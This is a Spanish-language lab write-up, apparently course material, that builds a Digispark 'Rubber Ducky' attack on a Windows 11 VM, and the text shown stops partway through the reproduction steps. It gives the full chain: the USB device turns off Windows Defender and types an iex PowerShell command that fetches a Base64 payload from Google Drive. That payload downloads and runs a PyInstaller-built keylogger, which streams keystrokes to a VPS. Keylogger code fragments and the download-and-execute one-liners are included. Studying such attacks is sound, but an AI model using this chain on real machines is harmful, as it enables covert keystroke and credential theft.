---
icon: command
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# RubberDucky + Keylogger

## Índice

- [Introducción](#introduccion)

  - [1.1. Contexto](#11-contexto)
  - [1.2. Objetivos didácticos](#12-objetivos-didacticos)
  - [1.3. Alcance](#13-alcance)
- [Desarrollo de la práctica](#desarrollo-de-la-practica)

  - [ARQUITECTURA GENERAL DEL LABORATORIO](#arquitectura-general-del-laboratorio)
    - [2.1. Componentes](#21-componentes)
  - [FUNDAMENTOS TEÓRICOS: TCP/IP Y THREE-WAY HANDSHAKE](#fundamentos-teoricos-tcpip-y-three-way-handshake)
    - [3.1. El three-way handshake](#31-el-three-way-handshake)
    - [3.2. El flag PSH y los ACKs](#32-el-flag-psh-y-los-acks)
    - [3.3. Full-duplex](#33-full-duplex)
    - [3.4. Aplicación al laboratorio](#34-aplicacion-al-laboratorio)
  - [DESARROLLO DEL CLIENTE (CLIENTE.EXE)](#desarrollo-del-cliente-clienteexe)
    - [4.1. Funcionalidad](#41-funcionalidad)
    - [4.2. Estructura del código](#42-estructura-del-codigo)
    - [4.3. Fragmentos clave](#43-fragmentos-clave)
    - [4.4. Formato de los eventos](#44-formato-de-los-eventos)
  - [DESARROLLO DEL SERVIDOR (SERVER.PY)](#desarrollo-del-servidor-serverpy)
    - [5.1. Funcionalidad](#51-funcionalidad)
    - [5.2. Estructura del código](#52-estructura-del-codigo)
    - [5.3. Modo --clean](#53-modo---clean)
    - [5.4. Fragmentos clave](#54-fragmentos-clave)
  - [COMPILACIÓN DEL CLIENTE CON PYINSTALLER](#compilacion-del-cliente-con-pyinstaller)
    - [6.1. Preparación del entorno de compilación](#61-preparacion-del-entorno-de-compilacion)
    - [6.2. Comando de compilación](#62-comando-de-compilacion)
    - [6.3. Resultado](#63-resultado)
    - [6.4. Nota sobre falsos positivos](#64-nota-sobre-falsos-positivos)
  - [PREPARACIÓN DEL VPS](#preparacion-del-vps)
    - [7.1. Copiar cliente.exe al VPS](#71-copiar-clienteexe-al-vps)
    - [7.2. Servir los archivos por HTTP](#72-servir-los-archivos-por-http)
    - [7.3. Abrir el puerto en el firewall](#73-abrir-el-puerto-en-el-firewall)
  - [CODIFICACIÓN DEL PAYLOAD EN BASE64](#codificacion-del-payload-en-base64)
    - [8.1. El payload original](#81-el-payload-original)
    - [8.2. Por qué Base64](#82-por-que-base64)
    - [8.3. Codificación con UTF-16LE](#83-codificacion-con-utf-16le)
    - [8.4. Guardar sin newline final](#84-guardar-sin-newline-final)
    - [8.5. Subida a Google Drive](#85-subida-a-google-drive)
    - [8.6. Alternativa: servir el b64.txt desde el VPS](#86-alternativa-servir-el-b64txt-desde-el-vps)
  - [DESARROLLO DEL RUBBER DUCKY (DIGISPARK)](#desarrollo-del-rubber-ducky-digispark)
    - [9.1. Estructura del sketch](#91-estructura-del-sketch)
    - [9.2. El problema del layout del teclado](#92-el-problema-del-layout-del-teclado)
    - [9.3. La tabla de traducción](#93-la-tabla-de-traduccion)
    - [9.4. Delays críticos](#94-delays-criticos)
    - [9.5. Fase 0: desactivar Defender](#95-fase-0-desactivar-defender)
    - [9.6. Fase 1 y 2: abrir cmd y teclear el comando](#96-fase-1-y-2-abrir-cmd-y-teclear-el-comando)
    - [9.7. Fase 3: limpieza](#97-fase-3-limpieza)
  - [REPRODUCCIÓN PASO A PASO](#reproduccion-paso-a-paso)
    - [10.1. Preparación del entorno](#101-preparacion-del-entorno)
    - [10.2. En el VPS](#102-en-el-vps)
    - [10.3. En otra terminal del VPS (para recibir eventos)](#103-en-otra-terminal-del-vps-para-recibir-eventos)
    - [10.4. En la VM Windows](#104-en-la-vm-windows)
    - [1. Verificamos la conectividad al VPS:](#1-verificamos-la-conectividad-al-vps)
    - [2. Añadimos una exclusión de Defender (opcional, si el sketch ya lo desactiva):](#2-anadimos-una-exclusion-de-defender-opcional-si-el-sketch-ya-lo-desactiva)
    - [10.5. Enchufar el Digispark](#105-enchufar-el-digispark)
    - [10.6. Verificar la ejecución](#106-verificar-la-ejecucion)
  - [VERIFICACIÓN DE LA CONEXIÓN TCP CON WIRESHARK](#verificacion-de-la-conexion-tcp-con-wireshark)
    - [11.1. Capturar el tráfico del keylogger](#111-capturar-el-trafico-del-keylogger)
    - [11.2. Analizar el .pcap en Wireshark](#112-analizar-el-pcap-en-wireshark)
    - [11.3. Filtros útiles](#113-filtros-utiles)
    - [11.4. Secuencia esperada](#114-secuencia-esperada)
    - [11.5. Análisis didáctico](#115-analisis-didactico)
    - [11.6. Ejercicio complementario: three-way handshake con nc](#116-ejercicio-complementario-three-way-handshake-con-nc)
  - [ANÁLISIS DEFENSIVO: CÓMO SE DETECTA](#analisis-defensivo-como-se-detecta)
    - [12.1. En el endpoint (Sysmon + Defender)](#121-en-el-endpoint-sysmon-defender)
    - [12.2. En la red](#122-en-la-red)
    - [12.3. Lecciones defensivas](#123-lecciones-defensivas)
- [Conclusiones](#conclusiones)

## Introducción

### 1.1. Contexto

En esta práctica construimos, paso a paso, un ataque de tipo Rubber Ducky con exfiltración de datos en un laboratorio completamente controlado. La premisa de partida es simple: para poder defender un equipo con criterio, antes tenemos que entender cómo ataca el adversario. El artefacto final es un Digispark ATTiny85 que se hace pasar por un teclado USB: al conectarlo a un equipo Windows, desactiva Windows Defender, teclea un comando de PowerShell que descarga un payload ofuscado en Base64 y lo ejecuta, y ese payload descarga y lanza un cliente keylogger que se comunica con un VPS de laboratorio por TCP enviando en tiempo real todas las pulsaciones del teclado.

### 1.2. Objetivos didácticos

- Comprender el funcionamiento de la emulación de teclado USB (HID) y cómo se explota como vector de ataque.
- Construir un cliente-servidor con sockets TCP en Python que capture y canalice las pulsaciones del teclado.
- Entender la ofuscación de payloads mediante Base64 y -EncodedCommand.
- Practicar la detección del ataque (Sysmon, Defender y análisis de red con Wireshark, estudiando el three-way handshake de TCP).

### 1.3. Alcance

- Entorno: laboratorio virtualizado aislado.
- Víctima: VM con Windows 11.
- Atacante: VPS propio (Ubuntu) con IP pública.
- Hardware: Digispark ATTiny85 (emulador de teclado USB).

## Desarrollo de la práctica

### ARQUITECTURA GENERAL DEL LABORATORIO

<figure><img src="../.gitbook/assets/practica-2-02.png" alt=""><figcaption>Ilustración 1</figcaption></figure>

```text
┌─────────────────────┐       USB (HID)       ┌─────────────────────┐
│  Digispark          │ ────────────────────  │  VM Windows 11      │
│  (Rubber Ducky)     │  teclea comandos      │  (víctima)          │
└─────────────────────┘                       └──────────┬──────────┘
                                                         │
                                                         │ HTTPS (descarga Base64)
                                                         ▼
                                              ┌─────────────────────┐
                                              │  Google Drive       │
                                              │  (b64.txt)          │
                                              └─────────────────────┘
                                                         │
                                                         │ PowerShell decodifica y ejecuta
                                                         ▼
                                              ┌─────────────────────┐
                                              │  VPS Ubuntu         │
                                              │  <IP_PUBLIC>       │
                                              │  ┌───────────────┐  │
                                              │  │ http.server   │  │ ← sirve cliente.exe
                                              │  │ server.py     │  │ ← recibe teclas
                                              │  └───────────────┘  │
                                              └─────────────────────┘
                                                         ▲
                                                         │ TCP 5782
                                                         │ NDJSON
                                                         │
                                              ┌─────────────────────┐
                                              │  cliente.exe        │
                                              │  (en la VM Windows) │
                                              └─────────────────────┘
```

<figure><img src="../.gitbook/assets/practica-2-01.png" alt=""><figcaption>Ilustración 1 - Esquema resumen de ataque completo</figcaption></figure>

#### 2.1. Componentes

| Componente | Rol |
| --- | --- |
| Digispark | Emula un teclado USB y teclea un comando en la VM Windows. |
| Google Drive | Aloja el Base64 del payload de descarga. |
| VM Windows | Ejecuta el comando, descarga el cliente y lo lanza. |
| VPS Ubuntu | Sirve cliente.exe por HTTP y escucha la conexión del cliente. |
| cliente.exe | Captura las pulsaciones y las envía por TCP al VPS. |
| server.py | Recibe los eventos y los muestra por consola. |

*Tabla 1 - Componentes para el ataque*

### FUNDAMENTOS TEÓRICOS: TCP/IP Y THREE-WAY HANDSHAKE

Antes de describir el ataque, tenemos que entender sobre qué construimos. El cliente y el servidor se comunican por TCP sobre IP. Este apartado resume lo esencial.

#### 3.1. El three-way handshake

TCP es un protocolo orientado a conexión. Antes de intercambiar datos, ambos extremos deben establecer la conexión mediante el three-way handshake:

<figure><img src="../.gitbook/assets/practica-2-03.png" alt=""><figcaption>Ilustración 3</figcaption></figure>

```text
CLIENTE                                     SERVIDOR
   │                                            │
   │  ① [SYN] Seq=x         ───────────────  │
   │                                            │
   │  ②  ──────────── [SYN, ACK] Seq=y, Ack=x+1
   │                                            │
   │  ③ [ACK] Ack=y+1       ───────────────  │
   │                                            │
   │  ══════ conexión establecida ══════        │
```

1. SYN: el cliente quiere conectar. Envía un paquete con el flag SYN y un número de secuencia inicial aleatorio (Seq=x).

2. SYN-ACK: el servidor acepta y responde con SYN + ACK. Confirma el Seq del cliente (Ack=x+1) y propone el suyo (Seq=y).

3. ACK: el cliente confirma el Seq del servidor (Ack=y+1). La conexión queda establecida.

Es el mínimo de paquetes para que ambos extremos estén seguros de que el otro está ahí y de que los números de secuencia están sincronizados.

<figure><img src="../.gitbook/assets/practica-2-04.jpeg" alt=""><figcaption>Ilustración 2 - Canal TCP con nc y wireshark</figcaption></figure>

#### 3.2. El flag PSH y los ACKs

Una vez establecida la conexión, cuando una aplicación envía datos:

- El emisor manda un segmento con PSH + ACK y el payload.
- El receptor responde con un ACK puro (sin payload) para confirmar la recepción.

En el caso del keylogger, cada línea NDJSON ({"kind":"press","value":"h",...}\n) se traduce en:

```text
CLIENTE → VPS:  [PSH, ACK]  {"kind":"press","value":"h",...}\n
VPS → CLIENTE:  [ACK]                 ← el kernel confirma
```

El flag PSH (Push) fuerza la entrega inmediata de los datos a la aplicación del otro lado, sin esperar a llenar buffers. Es lo que permite que las pulsaciones se reciban en tiempo real en el VPS.

<figure><img src="../.gitbook/assets/practica-2-05.jpeg" alt=""><figcaption>Ilustración 3 - Demostración de comunicación por TCP</figcaption></figure>

#### 3.3. Full-duplex

TCP es full-duplex: una vez establecida la conexión, ambos extremos pueden enviar y recibir simultáneamente, cada uno con su propio número de secuencia y su propio buffer. En este laboratorio, el cliente envía y el servidor solo ACKea, pero el canal soportaría tráfico bidireccional sin cambios.

#### 3.4. Aplicación al laboratorio

Cada conexión de cliente.exe al VPS implica:

1. Three-way handshake (SYN, SYN-ACK, ACK).

2. Envío continuo de eventos NDJSON (PSH-ACK).

3. ACKs del VPS.

4. Cierre (FIN-ACK, FIN-ACK, ACK) al terminar.

Todo esto lo podemos observar en Wireshark en el laboratorio, como detallamos en la sección 11.

### DESARROLLO DEL CLIENTE (CLIENTE.EXE)

El cliente es un script en Python que compilamos a un ejecutable Windows autocontenido.

#### 4.1. Funcionalidad

1. Captura las pulsaciones de teclado del sistema donde corre, usando la librería pynput.

2. Encola los eventos en una queue.Queue thread-safe.

3. Envía los eventos por TCP al servidor en formato NDJSON (una línea JSON por evento terminada en \n).

4. Reconexión automática con backoff exponencial si la conexión cae.

5. Cierre limpio al recibir SIGINT o SIGTERM.

#### 4.2. Estructura del código

El código está dividido en clases con responsabilidades claras:

| Clase | Responsabilidad |
| --- | --- |
| Config | Lee la configuración desde CLI, variables de entorno o un archivo cliente.ini. |
| KeyboardCapture | Envuelve pynput y publica eventos en una cola. |
| TcpSender | Hilo consumidor que drena la cola y los envía por TCP. |
| ClientApp | Orquesta todo, instala manejadores de señal y cierra limpiamente. |

*Tabla 2 - Estructura del codigo*

#### 4.3. Fragmentos clave

Captura de teclado:

<figure><img src="../.gitbook/assets/practica-2-06.png" alt=""><figcaption>Ilustración 6</figcaption></figure>

```python
self._listener = keyboard.Listener(
    on_press=lambda k: self._emit("press", k),
    on_release=lambda k: self._emit("release", k),
)
```

Envío por TCP:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 7</figcaption></figure>

```text
for ev in batch:
    line = json.dumps(ev, ensure_ascii=False) + "\n"
    sock.sendall(line.encode("utf-8"))
```

Reconexión con backoff:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 8</figcaption></figure>

```python
except OSError as exc:
    self._log.error("Error de envío: %s. Reconectando…", exc)
    sock = self._connect()
```

#### 4.4. Formato de los eventos

Cada evento es una línea NDJSON:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 9</figcaption></figure>

```text
{"kind": "press", "value": "h", "ts": 1759000000.123}
{"kind": "release", "value": "h", "ts": 1759000000.145}
{"kind": "press", "value": "o", "ts": 1759000000.188}
```

Esto permite al servidor reconstruir el flujo de teclado y presentarlo en un formato legible.

<figure><img src="../.gitbook/assets/practica-2-08.png" alt=""><figcaption>Ilustración 4 - Código de client.py función KeyboardCapture</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-09.png" alt=""><figcaption>Ilustración 5 - Código de client.py función TcpSender</figcaption></figure>

Probamos el “client.py” ejecutándolo y desde nuestro VPS estamos a la escucha con el “server.py” para comprobar que recibimos la conexión y que las teclas llegan de forma correcta.

```text
python3 server.py --ip 0.0.0.0 --port <PORT_PUBLIC> --clean
```

<figure><img src="../.gitbook/assets/practica-2-10.jpeg" alt=""><figcaption>Ilustración 6 - Demostración de conexión keylogger</figcaption></figure>

### DESARROLLO DEL SERVIDOR (SERVER.PY)

El servidor escucha en un puerto TCP y muestra los eventos recibidos.

#### 5.1. Funcionalidad

1. Escucha en un puerto configurable.

2. Acepta múltiples conexiones concurrentes (un hilo por cliente).

3. Parseo de NDJSON: cada línea se deserializa a un diccionario.

4. Modo --clean: muestra solo el texto tecleado, agrupado por ráfagas.

5. Modo clásico: muestra cada evento con timestamp, IP y valor.

#### 5.2. Estructura del código

| Clase | Responsabilidad |
| --- | --- |
| Config | Lee la configuración desde CLI y variables de entorno. |
| ConnectionHandler Renderer / CleanRenderer | Un hilo por conexión entrante, lee NDJSON y publica en la cola. |
| TcpServer | Socket principal, accept() en bucle, cierre limpio. |

*Tabla 3 – Estructura de código de server.py*

#### 5.3. Modo --clean

Con --clean, el servidor transforma el flujo de eventos en texto legible:

- Solo procesa eventos press (los release se ignoran).
- Solo añade caracteres imprimibles.
- Traduce teclas especiales a tokens: [ENTER], [TAB], [WINDOWS], [SHIFT], [CTRL], [ALT]...
- Cierra la línea tras N segundos sin teclas (idle timeout).
- No genera líneas vacías.

Ejemplo de salida:

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Ilustración 13</figcaption></figure>

```text
[clean] teclas en vivo (Ctrl+C para salir)
------------------------------------------------------------
[14:22:31] hola mundo
[14:22:48] esto es una prueba
[14:23:05] [WINDOWS]+rcmd[ENTER]
```

#### 5.4. Fragmentos clave

Aceptar conexiones:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 14</figcaption></figure>

```python
conn, addr = self._sock.accept()
h = ConnectionHandler(conn, addr, self._event_queue, self._log)
h.start()
```

Parseo de NDJSON:

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Ilustración 15</figcaption></figure>

```python
while b"\n" in buf:
    line, buf = buf.split(b"\n", 1)
    if not line.strip():
        continue
    self._process_line(line)
```

<figure><img src="../.gitbook/assets/practica-2-12.jpeg" alt=""><figcaption>Ilustración 7 -  Código de server.py función TcpServer</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-13.png" alt=""><figcaption>Ilustración 8 - Código de server.py función CleanRenderer</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-14.jpeg" alt=""><figcaption>Ilustración 9 - Escucha de server.py para la recepción de cliente.exe</figcaption></figure>

### COMPILACIÓN DEL CLIENTE CON PYINSTALLER

Para que el cliente funcione en cualquier Windows sin necesidad de instalar Python ni dependencias, lo compilamos a un ejecutable autocontenido.

#### 6.1. Preparación del entorno de compilación

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Ilustración 19</figcaption></figure>

```text
cd C:\Users\<USERNAME>\Desktop\keylogger
python -m venv .venv-build
.\.venv-build\Scripts\Activate.ps1
pip install --upgrade pip
pip install pynput pyinstaller
```

<figure><img src="../.gitbook/assets/practica-2-15.png" alt=""><figcaption>Ilustración 10 - Entorno virtual donde esta "pyinstaller"</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-16.png" alt=""><figcaption>Ilustración 11 - Instalación de las dependencias</figcaption></figure>

#### 6.2. Comando de compilación

```text
pyinstaller --onefile --noconsole --name cliente --clean --noconfirm
client.py
```

| Flag | Significado |
| --- | --- |
| --onefile | Un solo ejecutable, sin dependencias sueltas. |
| --noconsole | Sin ventana de consola (equivalente a pythonw). |
| --name cliente | Nombre del ejecutable final. |
| --clean | Limpia builds anteriores. |
| --noconfirm | No pregunta confirmación. |

<figure><img src="../.gitbook/assets/practica-2-17.png" alt=""><figcaption>Ilustración 12 - Compilación del client.py</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-18.png" alt=""><figcaption>Ilustración 13 - Resultado del script compilado</figcaption></figure>

#### 6.3. Resultado

En dist/cliente.exe obtenemos un binario de unos 8-15 MB que lleva embebidos:

- El intérprete CPython.
- Todas las DLLs estándar.
- La librería pynput y sus dependencias.
- El código del cliente.

<figure><img src="../.gitbook/assets/practica-2-19.png" alt=""><figcaption>Ilustración 14 - Integridad del ejecutable EXE</figcaption></figure>

#### 6.4. Nota sobre falsos positivos

PyInstaller genera binarios que Windows Defender suele marcar como sospechosos (Trojan:Win32/Wacatac.B!ml), sobre todo si:

- El binario tiene hook de teclado (pynput usa SetWindowsHookEx con WH_KEYBOARD_LL).
- Abre conexiones TCP salientes a IPs privadas o poco comunes.
- No está firmado digitalmente.

Esto es didáctico: estamos viendo cómo un EDR detecta por comportamiento, no solo por firma. En el laboratorio, añadimos una exclusión para permitir la ejecución.

### PREPARACIÓN DEL VPS

El VPS actúa como centro de mando del ataque:

- Sirve el archivo cliente.exe por HTTP.
- Sirve el archivo b64.txt con el payload Base64.
- Escucha conexiones TCP entrantes del cliente.

#### 7.1. Copiar cliente.exe al VPS

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 25</figcaption></figure>

```text
mkdir -p /home/ubuntu/keylogger/dist
# Copiar cliente.exe compilado desde el entorno de build
ls -la /home/ubuntu/keylogger/dist/cliente.exe
```

<figure><img src="../.gitbook/assets/practica-2-20.jpeg" alt=""><figcaption>Ilustración 15 - Archivos en VPS</figcaption></figure>

#### 7.2. Servir los archivos por HTTP

```bash
cd /home/ubuntu/keylogger
sudo python3 -m http.server 5782 --bind 0.0.0.0
```

Esto expone:

```text
http://<IP_PUBLIC>:5782/b64.txt
http://< IP_PUBLIC >:5782/dist/cliente.exe
```

<figure><img src="../.gitbook/assets/practica-2-21.jpeg" alt=""><figcaption>Ilustración 16 - Descarga del archivo del VPS a la victima</figcaption></figure>

#### 7.3. Abrir el puerto en el firewall

```bash
sudo iptables -I INPUT 5 -p tcp --dport 5782 -j ACCEPT
```

En Oracle Cloud, además, tenemos que añadir la Ingress Rule correspondiente en la VCN Security List.

<figure><img src="../.gitbook/assets/practica-2-22.jpeg" alt=""><figcaption>Ilustración 17 - Reglas firewall de iptables</figcaption></figure>

### CODIFICACIÓN DEL PAYLOAD EN BASE64

Aquí es donde aplicamos ofuscación para evitar problemas con caracteres especiales en la VM Windows y para complicar el análisis superficial.

#### 8.1. El payload original

El payload que queremos ejecutar en la VM Windows es un one-liner de PowerShell:

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Ilustración 29</figcaption></figure>

```powershell
$d=@([Environment]::GetFolderPath('Desktop'),(Join-Path $env:USERPROFILE
'Desktop'),(Join-Path $env:USERPROFILE 'Escritorio'))|?{Test-Path
$_}|select -First 1;$c=Join-Path $d 'noMirarAqui';New-Item -ItemType
Directory -Path $c -Force|Out-Null;$e=Join-Path $c 'cliente.exe';iwr
'http://<IP_PUBLIC>:5782/cliente.exe' -OutFile $e;Unblock-File $e;& $e
```

Qué hace, paso a paso:

1. Detecta el escritorio real del usuario (respetando redirecciones a OneDrive y variantes de idioma).

2. Crea la carpeta noMirarAqui en él.

3. Construye la ruta del ejecutable.

4. Descarga cliente.exe desde el VPS.

5. Lo desbloquea (Unblock-File) para evitar el bloqueo de zona.

6. Lo ejecuta.

#### 8.2. Por qué Base64

- Evita caracteres problemáticos: el comando contiene $, (), [], |, {}, :, /, ', etc. Al codificarlo, lo convertimos a un conjunto de caracteres limitado a A-Z a-z 0-9 + / =.
- Permite usar -EncodedCommand: PowerShell ofrece este flag específicamente para aceptar comandos codificados en Base64.
- Dificulta el análisis superficial: un humano que vea la cadena no puede leerla directamente.

#### 8.3. Codificación con UTF-16LE

- EncodedCommand espera Base64 de UTF-16LE, no de UTF-8. Este es el error más común. En

PowerShell:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 30</figcaption></figure>

```text
$payload = '$d=@([Environment]::GetFolderPath(''Desktop''),...'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($payload)
$b64 = [System.Convert]::ToBase64String($bytes)
```

La codificación ::Unicode es UTF-16LE. El resultado es algo así:

<figure><img src="../.gitbook/assets/practica-2-06.png" alt=""><figcaption>Ilustración 31</figcaption></figure>

```text
JABkAD0AQAAoAFsARQBuAHYAaQByAG8AbgBtAGUAbgB0AF0AOgA6AEcAZQB0AEYAbwBsAGQAZQ
ByAFAAYQB0AGgAKAAnAEQAZQBzAGsAdABvAHAAJwApACwAKABKAG8AaQBuAC0AUABhAHQAaAAg
ACQAZQBuAHYAOgBVAFMARQBSAFAAUgBPAEYASQBMAEUAIAAnAEQAZQBzAGsAdABvAHAAJwApAC
wAKABKAG8AaQBuAC0AUABhAHQAaAAg...
```

<figure><img src="../.gitbook/assets/practica-2-23.png" alt=""><figcaption>Ilustración 18 - Codificar payload en base64</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-24.png" alt=""><figcaption>Ilustración 19 - Decodificar base64 para mostrar comando original</figcaption></figure>

#### 8.4. Guardar sin newline final

Es crítico que el archivo b64.txt no tenga salto de línea final:

```text
printf '%s' '<BASE64>' > b64.txt
truncate -s -1 b64.txt   # si hubiera newline
```

Un newline final rompería la decodificación.

<figure><img src="../.gitbook/assets/practica-2-25.png" alt=""><figcaption>Ilustración 20 - Verificación del b64.txt</figcaption></figure>

#### 8.5. Subida a Google Drive

Subimos b64.txt a Drive, lo hacemos público ("Cualquier persona con el enlace"), y obtenemos el ID del archivo. La URL de descarga directa es:

```text
https://drive.google.com/uc?export=download&id=1COqwiquFMWthswweBpF68y8DbE
lp37uA
```

{% hint style="info" %}
Nota: Drive a veces interpone una página de confirmación para archivos "sospechosos". Si eso ocurre, tenemos que usar el VPS en lugar de Drive.
{% endhint %}

<figure><img src="../.gitbook/assets/practica-2-26.png" alt=""><figcaption>Ilustración 21 - Contenido del b64.txt desde Drive</figcaption></figure>

#### 8.6. Alternativa: servir el b64.txt desde el VPS

Más robusto que Drive:

```text
printf '%s' '<BASE64>' > /home/ubuntu/keylogger/b64.txt
# Servido automáticamente por el python3 -m http.server
```

Y en el Digispark usamos http://<IP>:5782/b64.txt en lugar de la URL de Drive.

### DESARROLLO DEL RUBBER DUCKY (DIGISPARK)

El Digispark ATTiny85 lo programamos para presentarse al sistema como un teclado USB y teclear un comando que lanza todo el ataque.

#### 9.1. Estructura del sketch

El sketch tiene cuatro fases:

1. Fase 0: desactivar Windows Defender.

2. Fase 1: abrir cmd.

3. Fase 2: teclear el comando de PowerShell que descarga y ejecuta el payload.

4. Fase 3: cerrar ventanas.

<figure><img src="../.gitbook/assets/practica-2-27.png" alt=""><figcaption>Ilustración 22 - Estructura del sketch</figcaption></figure>

#### 9.2. El problema del layout del teclado

El Digispark envía scancodes US. Si la VM Windows tiene layout español, los caracteres no coinciden. Por ejemplo:

En Arduino Sale en pantalla (ES)

[ ` | ] + " ¨ : Ñ - ' = ¡

*Tabla 4 - Comparativa de diferencias entre teclados*

Esto obliga a traducir cada carácter del comando al scancode US que produce el carácter correcto en un Windows español.

#### 9.3. La tabla de traducción

A partir de pruebas empíricas, construimos una tabla de conversión. Por ejemplo:

| Carácter deseado (ES) |
| --- |
| " sendKeyStroke(SC_2, SHIFT) |
| : sendKeyStroke(SC_PERIOD, SHIFT) |
| / sendKeyStroke(SC_7, SHIFT) |
| ( sendKeyStroke(SC_8, SHIFT) |
| ) sendKeyStroke(SC_9, SHIFT) |
| = sendKeyStroke(SC_0, SHIFT) |
| [ sendKeyStroke(SC_LBRACKET, ALT+CTRL) |
| ] sendKeyStroke(SC_RBRACKET, ALT+CTRL) |
| ? sendKeyStroke(SC_MINUS, SHIFT) |
| & sendKeyStroke(SC_6, SHIFT) |
| - sendKeyStroke(SC_SLASH, 0) |
| ' sendKeyStroke(SC_MINUS, 0) |

*Tabla 5 - Traducción a Arduino de teclas*

Estas combinaciones las encapsulamos en funciones auxiliares (out_dquote, out_colon, out_lparen, etc.) para que el sketch principal sea legible.

#### 9.4. Delays críticos

Cada sendKeyStroke se separa del siguiente por 90 ms. Cada print también lleva su delay. Esto evita que Windows "pierda" pulsaciones al procesar la cadena.

Además, entre caracteres problemáticos consecutivos (por ejemplo, los dos (( de FromBase64String(() hay delays mayores (200 ms) para asegurar que cada combinación con Shift se procesa completa antes de la siguiente.

<figure><img src="../.gitbook/assets/practica-2-28.png" alt=""><figcaption>Ilustración 23 - Delays críticos</figcaption></figure>

#### 9.5. Fase 0: desactivar Defender

El sketch abre Configuración → Seguridad de Windows con Win+S, escribe seguridad, navega con Tab y pulsa Space para desactivar la protección en tiempo real.

<figure><img src="../.gitbook/assets/practica-2-29.png" alt=""><figcaption>Ilustración 38</figcaption></figure>

```python
DigiKeyboard.sendKeyStroke(KEY_S, MOD_GUI_LEFT);
DigiKeyboard.delay(800);
DigiKeyboard.print("seguridad");
DigiKeyboard.sendKeyStroke(KEY_ENTER);
// ... tabs y enter para llegar al toggle
DigiKeyboard.sendKeyStroke(KEY_SPACE);
```

Por qué es necesario: cliente.exe es un binario de PyInstaller con hook de teclado. Defender lo pone en cuarentena al instante si la protección está activa.

Por qué es didáctico: la desactivación de Defender es una de las primeras señales que un EDR captura. En Sysmon, dispara eventos, y en Defender ATP, alerta directa.

<figure><img src="../.gitbook/assets/practica-2-30.png" alt=""><figcaption>Ilustración 24 - Desactivar Windows Defender</figcaption></figure>

#### 9.6. Fase 1 y 2: abrir cmd y teclear el comando

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 40</figcaption></figure>

```python
DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
DigiKeyboard.print("cmd");
DigiKeyboard.sendKeyStroke(KEY_ENTER);
```

Y a continuación, el comando completo, tecleado carácter por carácter:

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Ilustración 41</figcaption></figure>

```powershell
powershell -Command "iex
([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64Str
ing(([System.Text.Encoding]::UTF8.GetString((iwr -UseBasicParsing
'https://drive.google.com/uc?export=download&id=1COqwiquFMWthswweBpF68y8Db
Elp37uA').Content).Trim()))))"
```

Este comando:

1. Descarga el b64.txt de Drive.

2. Convierte los bytes a string UTF-8.

3. Aplica Trim() para limpiar espacios y saltos.

4. Decodifica Base64 (UTF-16LE) a string.

5. Ejecuta el string resultante con iex.

El resultado final es la ejecución del one-liner, que descarga y lanza cliente.exe.

#### 9.7. Fase 3: limpieza

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 42</figcaption></figure>

```python
DigiKeyboard.print("exit");
DigiKeyboard.sendKeyStroke(KEY_F4, MOD_ALT_LEFT);  // cierra Seguridad de
Windows
```

### REPRODUCCIÓN PASO A PASO

#### 10.1. Preparación del entorno

1. VM Windows 11 con layout español.

2. VPS Ubuntu con IP pública <IP_PUBLIC>.

3. Digispark flasheado con el sketch.

4. Cuenta de Google Drive para alojar b64.txt.

#### 10.2. En el VPS

<figure><img src="../.gitbook/assets/practica-2-33.png" alt=""><figcaption>Ilustración 43</figcaption></figure>

```bash
# 1. Crear la carpeta del proyecto
mkdir -p /home/ubuntu/keylogger/dist
cd /home/ubuntu/keylogger
# 2. Copiar cliente.exe compilado (desde el entorno de build)
#    (transferencia por scp, rsync, o como corresponda)
# 3. Verificar que el cliente está accesible
ls -la dist/cliente.exe
# 4. Crear b64.txt con el Base64 del payload (sin newline final)
printf '%s' 'JABkAD0AQAAoAFsARQBu...' > b64.txt
truncate -s -1 b64.txt
# 5. Abrir el puerto en iptables
sudo iptables -I INPUT 5 -p tcp --dport 5782 -j ACCEPT
# 6. Servir HTTP
sudo python3 -m http.server 5782 --bind 0.0.0.0
```

<figure><img src="../.gitbook/assets/practica-2-31.jpeg" alt=""><figcaption>Ilustración 25 - Archivos en el VPS</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-32.jpeg" alt=""><figcaption>Ilustración 26 - Servidor de python3 para suministrar archivos</figcaption></figure>

#### 10.3. En otra terminal del VPS (para recibir eventos)

```text
cd /home/ubuntu/keylogger
python3 server.py --ip 0.0.0.0 --port 5782 --clean
```

Debe aparecer:

<figure><img src="../.gitbook/assets/practica-2-06.png" alt=""><figcaption>Ilustración 46</figcaption></figure>

```text
[clean] teclas en vivo (Ctrl+C para salir)
------------------------------------------------------------
2026-XX-XX XX:XX:XX | INFO | MainThread | Escuchando en 0.0.0.0:5782
(modo=clean, idle_timeout=5.0s).
```

#### 10.4. En la VM Windows

#### 1. Verificamos la conectividad al VPS:

```text
Test-NetConnection -ComputerName <IP_PUBLIC> -Port 5782
